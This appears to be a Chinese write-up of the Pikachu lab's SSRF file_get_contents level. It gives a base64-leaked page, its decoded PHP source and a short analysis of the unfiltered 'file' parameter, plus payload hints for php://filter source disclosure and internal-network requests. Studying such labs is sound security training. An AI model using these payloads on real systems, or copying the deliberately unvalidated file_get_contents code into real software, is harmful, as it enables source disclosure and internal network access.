ICAgICAgPC9saT4KICAgICAgICAgICAgICAgIDxsaSBjbGFzcz0iYWN0aXZlIj7mpoLov7A8L2xpPgogICAgICAgICAgICA8L3VsPgogICAgICAgICAgICA8YSBocmVmPSIjIiBzdHlsZT0iZmxvYXQ6cmlnaHQiIGRhdGEtY29udGFpbmVyPSJib2R5IiBkYXRhLXRvZ2dsZT0icG9wb3ZlciIgZGF0YS1wbGFjZW1lbnQ9ImJvdHRvbSIgdGl0bGU9InRpcHMo5YaN54K55LiA5LiL5YWz6ZetKSIKICAgICAgICAgICAgICAgZGF0YS1jb250ZW50PSLlhYjkuobop6PkuIDkuItmaWxlX2dldF9jb250ZW50cygp55u45YWz5Ye95pWw55qE55So5rOV5ZCnIj4KICAgICAgICAgICAgICAgIOeCueS4gOS4i+aPkOekun4KICAgICAgICAgICAgPC9hPgogICAgICAgIDwvZGl2PgogICAgICAgIDxkaXYgY2xhc3M9InBhZ2UtY29udGVudCI+CgogICAgICAgICAgICA8YSBocmVmPSJzc3JmX2ZnYy5waHA/ZmlsZT08P3BocCBlY2hvICdodHRwOi8vJy4kX1NFUlZFUlsnSFRUUF9IT1NUJ10uJy8nLiRSRC4ndnVsL3NzcmYvc3NyZl9pbmZvL2luZm8yLnBocCc7Pz4iPuWPjeato+mDveivu+S6hizpgqPlsLHlnKjmnaXkuIDpppblkKc8L2E+CgogICAgICAgIDwvZGl2PjwhLS0gLy5wYWdlLWNvbnRlbnQgLS0+CiAgICA8L2Rpdj4KPC9kaXY+PCEtLSAvLm1haW4tY29udGVudCAtLT4KCgoKPD9waHAKaW5jbHVkZV9vbmNlICRQSUtBX1JPT1RfRElSIC4gJ2Zvb3Rlci5waHAnOwoKPz4K
```

base64 解码

```php
<?php
/**
 * Created by runner.han
 * There is nothing new under the sun
 */

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "ssrf_fgc.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$FILEDIR = $_SERVER['PHP_SELF'];
$RD = explode('/',$FILEDIR)[1] . '/';
$RD = $RD == 'vul/' ? '' : $RD;

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

//读取PHP文件的源码:php://filter/read=convert.base64-encode/resource=ssrf.php
//内网请求:http://x.x.x.x/xx.index
if(isset($_GET['file']) && $_GET['file'] !=null){
    $filename = $_GET['file'];
    $str = file_get_contents($filename);
    echo $str;
}

?>

<div class="main-content">
    <div class="main-content-inner">
        <div class="breadcrumbs ace-save-state" id="breadcrumbs">
            <ul class="breadcrumb">
                <li>
                    <i class="ace-icon fa fa-home home-icon"></i>
                    <a href="ssrf.php"></a>
                </li>
                <li class="active">概述</li>
            </ul>
            <a href="#" style="float:right" data-container="body" data-toggle="popover" data-placement="bottom" title="tips(再点一下关闭)"
               data-content="先了解一下file_get_contents()相关函数的用法吧">
                点一下提示~
            </a>
        </div>
        <div class="page-content">

            <a href="ssrf_fgc.php?file=<?php echo 'http://'.$_SERVER['HTTP_HOST'].'/'.$RD.'vul/ssrf/ssrf_info/info2.php';?>">反正都读了,那就在来一首吧</a>

        </div><!-- /.page-content -->
    </div>
</div><!-- /.main-content -->

<?php
include_once $PIKA_ROOT_DIR . 'footer.php';

?>

```

源码分析

```php
......

if(isset($_GET['file']) && $_GET['file'] !=null){
    $filename = $_GET['file'];
    $str = file_get_contents($filename);
    echo $str;
}
......
```

参数之间请求目录下存在的内容（文件），未做过滤或限制